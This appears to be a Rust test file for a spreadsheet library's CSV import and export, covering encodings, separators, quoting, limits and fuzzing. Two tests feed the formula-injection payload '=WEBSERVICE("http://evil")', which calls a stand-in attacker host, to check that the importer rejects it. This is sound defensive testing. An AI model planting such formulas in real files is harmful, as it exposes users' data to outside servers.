// SPDX-License-Identifier: Apache-2.0
//! `.csv` in and out (the design notes T6.1).
#![allow(clippy::unwrap_used)]

use zeyt_sheet_model::csv::{CsvDecimal, CsvEncoding, CsvOptions, CsvSeparator, csv_import};
use zeyt_sheet_model::{SheetBook, SheetSimplified, XlsxError};

const RU: CsvOptions = CsvOptions {
    separator: CsvSeparator::Semicolon,
    encoding: CsvEncoding::Utf8,
    decimal: CsvDecimal::Comma,
};
const AUTO: CsvOptions = CsvOptions {
    separator: CsvSeparator::Auto,
    encoding: CsvEncoding::Auto,
    decimal: CsvDecimal::Comma,
};

fn open(bytes: &[u8], options: CsvOptions) -> SheetBook {
    SheetBook::open(
        &csv_import(bytes.to_vec(), 5, options, "Лист 1".into())
            .unwrap()
            .state,
        5,
    )
    .unwrap()
}

fn shown(b: &SheetBook, row: u32, col: u32) -> String {
    let s = b.sheets()[0].id.clone();
    b.window(&s, row, 1, col, 1)
        .unwrap()
        .cells
        .first()
        .map(|c| c.display.clone())
        .unwrap_or_default()
}

#[test]
fn a_russian_csv_comes_in_with_numbers_and_formulas() {
    let b = open(
        "Статья;Сумма\nАренда;1 234,5\nЕда;\"10,5\"\nИтого;=SUM(B2:B3)\n".as_bytes(),
        RU,
    );
    assert_eq!(shown(&b, 0, 0), "Статья");
    assert_eq!(shown(&b, 1, 1), "1234.5");
    assert_eq!(shown(&b, 3, 1), "1245");
    assert_eq!(b.sheets()[0].rows, 100, "room to type");
}

#[test]
fn the_encoding_and_the_separator_are_found() {
    // «Имя,Город» in Windows-1251, separated by commas.
    let mut cp = encoding_rs::WINDOWS_1251
        .encode("Имя,Город\nАня,Алматы\n")
        .0
        .into_owned();
    let b = open(&cp, AUTO);
    assert_eq!(
        (shown(&b, 1, 0), shown(&b, 1, 1)),
        ("Аня".into(), "Алматы".into())
    );
    cp = [&[0xEF, 0xBB, 0xBF][..], "a\tb\n1\t2\n".as_bytes()].concat();
    let b = open(&cp, AUTO);
    assert_eq!(shown(&b, 1, 1), "2");
}

#[test]
fn quotes_and_line_ends_inside_fields_stay() {
    let b = open(b"\"a;b\";\"line\nnext\";\"say \"\"hi\"\"\"\n", RU);
    assert_eq!(shown(&b, 0, 0), "a;b");
    assert_eq!(shown(&b, 0, 2), "say \"hi\"");
}

#[test]
fn a_sheet_goes_out_with_values_and_a_report() {
    let a = SheetBook::create(1, "Лист 1", 10, 4).unwrap();
    let s = a.sheets()[0].id.clone();
    a.set_input(&s, 0, 0, "Сумма").unwrap();
    a.set_input(&s, 1, 0, "1234.5").unwrap();
    a.set_input(&s, 2, 0, "=A2*2").unwrap();
    a.set_input(&s, 3, 0, "=\"=cmd\"").unwrap();
    a.add_sheet("Лист 2", 3, 3).unwrap();
    let out = a.csv_export(&s, RU).unwrap();
    assert!(
        out.bytes.starts_with(&[0xEF, 0xBB, 0xBF]),
        "a BOM for Excel"
    );
    let text = String::from_utf8(out.bytes[3..].to_vec()).unwrap();
    assert_eq!(text, "Сумма\n1234,5\n2469\n'=cmd\n", "{text}");
    assert!(out.simplified.contains(&SheetSimplified::FormulasAsValues));
    assert!(out.simplified.contains(&SheetSimplified::OtherSheets));
    // And back: the values, not the formulas.
    let b = open(&out.bytes, RU);
    assert_eq!(
        (shown(&b, 1, 0), shown(&b, 2, 0)),
        ("1234.5".into(), "2469".into())
    );
    let cp = a
        .csv_export(
            &s,
            CsvOptions {
                encoding: CsvEncoding::Windows1251,
                ..RU
            },
        )
        .unwrap();
    assert_eq!(
        &cp.bytes[..5],
        &encoding_rs::WINDOWS_1251.encode("Сумма").0[..]
    );
}

#[test]
fn files_past_the_limits_are_refused() {
    let wide = format!("{}\n", vec!["x"; 1025].join(";"));
    assert_eq!(
        csv_import(wide.into_bytes(), 1, RU, "Л".into()).unwrap_err(),
        XlsxError::Limit("columns")
    );
    let evil = b"=WEBSERVICE(\"http://evil\")\n".to_vec();
    assert_eq!(
        csv_import(evil, 1, RU, "Л".into()).unwrap_err(),
        XlsxError::Formula
    );
    assert_eq!(
        csv_import(
            vec![b'a'; zeyt_sheet_model::csv::MAX_CSV + 1],
            1,
            RU,
            "Л".into()
        )
        .unwrap_err(),
        XlsxError::TooLarge
    );
}

#[test]
fn fuzz_the_reader() {
    let rounds: u64 = std::env::var("FUZZ_ROUNDS")
        .ok()
        .and_then(|s| s.parse().ok())
        .unwrap_or(300);
    let pieces: [&[u8]; 14] = [
        b";",
        b",",
        b"\t",
        b"\"",
        b"\"\"",
        b"\n",
        b"\r\n",
        b"1,5",
        b"=A1",
        b"=SUM(",
        b"\xff\xfe",
        b"\xd0",
        "Тест".as_bytes(),
        b" ",
    ];
    let mut x: u64 = 0xDEAD_BEEF_1234_5678;
    for _ in 0..rounds {
        let mut bytes = Vec::new();
        for _ in 0..(x % 200) {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            bytes.extend_from_slice(pieces[(x % pieces.len() as u64) as usize]);
        }
        if let Ok(i) = csv_import(bytes, 2, AUTO, "Л".into()) {
            let b = SheetBook::open(&i.state, 2).unwrap();
            assert!(b.within_limits());
            let s = b.sheets()[0].id.clone();
            b.csv_export(&s, RU).unwrap();
        }
    }
}

/// A field that starts like a formula and is none (`-"abc`, a reference outside the sheet) is text, as a person would
/// mark it; the rest of the file comes in. A formula the guard refuses still refuses the file.
#[test]
fn a_field_that_only_looks_like_a_formula_is_text() {
    let b = open(
        "a;b\n\"-\"\"abc\";=A1&\"!\"\n=B5000;-5\n+\"x;7\n".as_bytes(),
        RU,
    );
    assert_eq!(shown(&b, 1, 0), "-\"abc");
    assert_eq!(shown(&b, 1, 1), "a!");
    assert_eq!(shown(&b, 2, 0), "=B5000");
    assert_eq!(shown(&b, 2, 1), "-5");
    assert_eq!((shown(&b, 3, 0), shown(&b, 3, 1)), ("+\"x".into(), "7".into()));
    let s = b.sheets()[0].id.clone();
    assert_eq!(b.input(&s, 1, 0).unwrap(), "'-\"abc");
    assert_eq!(
        csv_import(
            b"x;-\"abc\n=WEBSERVICE(\"http://evil\")\n".to_vec(),
            1,
            RU,
            "Л".into()
        )
        .unwrap_err(),
        XlsxError::Formula
    );
}

/// Empty fields take no room: a file of separators is a sheet with nothing in it, and a field far to the right and
/// down keeps its place.
#[test]
fn empty_fields_are_places_not_cells() {
    let mut text = String::new();
    for _ in 0..2000 {
        text.push_str(&";".repeat(1023));
        text.push('\n');
    }
    text.push_str(&";".repeat(1000));
    text.push_str("x\n\n\n");
    let b = open(text.as_bytes(), RU);
    assert_eq!(shown(&b, 2000, 1000), "x");
    assert_eq!((b.sheets()[0].rows, b.sheets()[0].cols), (2001, 1024));
    let s = b.sheets()[0].id.clone();
    // Out again: the same rectangle of fields, written a row at a time.
    let out = b.csv_export(&s, RU).unwrap();
    let back = String::from_utf8(out.bytes[3..].to_vec()).unwrap();
    assert_eq!(back.lines().count(), 2001);
    assert!(back.lines().all(|line| line.len() >= 1000));
    assert!(back.ends_with(&format!("{}x\n", ";".repeat(1000))));
    let empty = open(";;;\n;;\n".as_bytes(), RU);
    assert_eq!(empty.sheets()[0].rows, 100);
    assert!(
        String::from_utf8(empty.csv_export(&empty.sheets()[0].id, RU).unwrap().bytes)
            .unwrap()
            .trim_start_matches('\u{feff}')
            .is_empty()
    );
}
